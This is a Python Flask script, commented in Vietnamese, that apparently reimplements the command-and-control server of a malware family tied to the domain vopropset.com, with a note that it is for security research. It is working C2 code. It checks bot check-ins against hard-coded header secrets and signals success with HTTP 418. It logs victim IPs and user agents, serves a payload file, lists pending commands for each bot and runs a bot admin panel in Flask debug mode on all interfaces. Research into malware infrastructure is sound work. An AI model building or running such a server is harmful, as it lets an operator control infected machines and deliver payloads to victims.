#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Command & Control Server - CHỈ ĐỂ NGHIÊN CỨU BẢO MẬT
Mô phỏng server vopropset.com để nghiên cứu malware behavior
"""

from flask import Flask, request, jsonify, render_template_string
import json
import sqlite3
from datetime import datetime
import threading
import time
import os
import hashlib
import random
import string

app = Flask(__name__)

# Database để lưu thông tin bot
def init_db():
    conn = sqlite3.connect('c2_bots.db')
    cursor = conn.cursor()
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS bots (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            bot_id TEXT UNIQUE,
            session_id TEXT,
            last_seen TIMESTAMP,
            system_info TEXT,
            status TEXT DEFAULT 'active',
            ip_address TEXT,
            user_agent TEXT,
            first_seen TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS commands (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            bot_id TEXT,
            command TEXT,
            status TEXT DEFAULT 'pending',
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            executed_at TIMESTAMP,
            result TEXT
        )
    ''')
    
    conn.commit()
    conn.close()

def generate_random_string(length=8):
    """Tạo chuỗi ngẫu nhiên"""
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length))

@app.route('/', methods=['POST'])
def command_control():
    """Endpoint chính để nhận kết nối từ malware"""
    try:
        # Lấy headers từ request
        ai = request.headers.get('ai')
        bl = request.headers.get('bl')
        fm = request.headers.get('fm')
        
        # Lấy thông tin client
        ip_address = request.remote_addr
        user_agent = request.headers.get('User-Agent', '')
        
        print(f"[{datetime.now()}] Connection attempt from {ip_address}")
        print(f"  Headers: ai={ai}, bl={bl}, fm={fm}")
        
        # Kiểm tra xác thực
        if ai != 'nfsnlksmfsTIT':
            print(f"  ❌ Unauthorized access attempt - Invalid AI: {ai}")
            return jsonify({'error': 'Unauthorized'}), 401
        
        if bl != 'Titan':
            print(f"  ❌ Invalid Bot ID: {bl}")
            return jsonify({'error': 'Invalid Bot ID'}), 401
        
        # Lưu thông tin bot vào database
        conn = sqlite3.connect('c2_bots.db')
        cursor = conn.cursor()
        
        # Kiểm tra bot đã tồn tại chưa
        cursor.execute('SELECT id FROM bots WHERE bot_id = ?', (bl,))
        existing_bot = cursor.fetchone()
        
        if existing_bot:
            # Cập nhật thông tin bot
            cursor.execute('''
                UPDATE bots SET 
                    session_id = ?, 
                    last_seen = ?, 
                    ip_address = ?, 
                    user_agent = ?, 
                    status = 'active'
                WHERE bot_id = ?
            ''', (fm, datetime.now(), ip_address, user_agent, bl))
        else:
            # Tạo bot mới
            cursor.execute('''
                INSERT INTO bots (bot_id, session_id, last_seen, ip_address, user_agent, status)
                VALUES (?, ?, ?, ?, ?, ?)
            ''', (bl, fm, datetime.now(), ip_address, user_agent, 'active'))
        
        conn.commit()
        conn.close()
        
        print(f"  ✅ Bot {bl} connected successfully")
        
        # Trả về HTTP 418 để xác nhận kết nối thành công
        # Đây là cách malware kiểm tra server có hoạt động không
        return '', 418
        
    except Exception as e:
        print(f"  ❌ Error in command_control: {e}")
        return jsonify({'error': 'Internal Server Error'}), 500

@app.route('/8cdb8c45-79cf-4000-bb2a-1782e03cce18.data')
def serve_payload():
    """Serve the malware payload"""
    try:
        with open('compiled/8cdb8c45-79cf-4000-bb2a-1782e03cce18.data', 'rb') as f:
            data = f.read()
        return data, 200, {'Content-Type': 'application/octet-stream'}
    except FileNotFoundError:
        return "Payload not found", 404

@app.route('/admin')
def admin_panel():
    """Admin panel để xem thông tin bot"""
    conn = sqlite3.connect('c2_bots.db')
    cursor = conn.cursor()
    
    # Lấy danh sách bot
    cursor.execute('SELECT * FROM bots ORDER BY last_seen DESC')
    bots = cursor.fetchall()
    
    # Lấy thống kê
    cursor.execute('SELECT COUNT(*) FROM bots WHERE status = "active"')
    active_bots = cursor.fetchone()[0]
    
    cursor.execute('SELECT COUNT(*) FROM bots')
    total_bots = cursor.fetchone()[0]
    
    conn.close()
    
    html = f"""
    <!DOCTYPE html>
    <html>
    <head>
        <title>C2 Server Admin Panel</title>
        <meta charset="utf-8">
        <style>
            body {{ font-family: Arial, sans-serif; margin: 20px; }}
            table {{ border-collapse: collapse; width: 100%; }}
            th, td {{ border: 1px solid #ddd; padding: 8px; text-align: left; }}
            th {{ background-color: #f2f2f2; }}
            .status-active {{ color: green; font-weight: bold; }}
            .status-inactive {{ color: red; }}
            .stats {{ background-color: #f0f0f0; padding: 10px; margin-bottom: 20px; }}
        </style>
    </head>
    <body>
        <h1>🤖 C2 Server Admin Panel</h1>
        
        <div class="stats">
            <h3>📊 Thống kê</h3>
            <p><strong>Active Bots:</strong> {active_bots}</p>
            <p><strong>Total Bots:</strong> {total_bots}</p>
            <p><strong>Last Update:</strong> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</p>
        </div>
        
        <h3>🔍 Danh sách Bot</h3>
        <table>
            <tr>
                <th>ID</th>
                <th>Bot ID</th>
                <th>Session ID</th>
                <th>First Seen</th>
                <th>Last Seen</th>
                <th>IP Address</th>
                <th>Status</th>
                <th>User Agent</th>
            </tr>
    """
    
    for bot in bots:
        status_class = "status-active" if bot[6] == "active" else "status-inactive"
        html += f"""
            <tr>
                <td>{bot[0]}</td>
                <td>{bot[1]}</td>
                <td>{bot[2]}</td>
                <td>{bot[8]}</td>
                <td>{bot[3]}</td>
                <td>{bot[5]}</td>
                <td class="{status_class}">{bot[6]}</td>
                <td>{bot[7][:50]}...</td>
            </tr>
        """
    
    html += """
        </table>
        
        <h3>📝 Logs</h3>
        <p>Xem logs trong console để theo dõi hoạt động real-time</p>
        
        <script>
            // Auto refresh mỗi 5 giây
            setTimeout(function() { location.reload(); }, 5000);
        </script>
    </body>
    </html>
    """
    
    return html

@app.route('/api/bots')
def api_bots():
    """API để lấy danh sách bot"""
    conn = sqlite3.connect('c2_bots.db')
    cursor = conn.cursor()
    cursor.execute('SELECT * FROM bots ORDER BY last_seen DESC')
    bots = cursor.fetchall()
    conn.close()
    
    result = []
    for bot in bots:
        result.append({
            'id': bot[0],
            'bot_id': bot[1],
            'session_id': bot[2],
            'last_seen': bot[3],
            'system_info': bot[4],
            'status': bot[6],
            'ip_address': bot[5],
            'user_agent': bot[7],
            'first_seen': bot[8]
        })
    
    return jsonify(result)

@app.route('/api/commands/<bot_id>')
def get_commands(bot_id):
    """API để lấy lệnh cho bot"""
    conn = sqlite3.connect('c2_bots.db')
    cursor = conn.cursor()
    cursor.execute('SELECT * FROM commands WHERE bot_id = ? AND status = "pending"', (bot_id,))
    commands = cursor.fetchall()
    conn.close()
    
    result = []
    for cmd in commands:
        result.append({
            'id': cmd[0],
            'command': cmd[2],
            'created_at': cmd[4]
        })
    
    return jsonify(result)

if __name__ == '__main__':
    print("🚀 Starting C2 Server...")
    print("📍 Server will run on http://0.0.0.0:8080")
    print("🔧 Admin panel: http://localhost:8080/admin")
    print("📊 API: http://localhost:8080/api/bots")
    print("=" * 50)
    
    init_db()
    app.run(host='0.0.0.0', port=8080, debug=True)
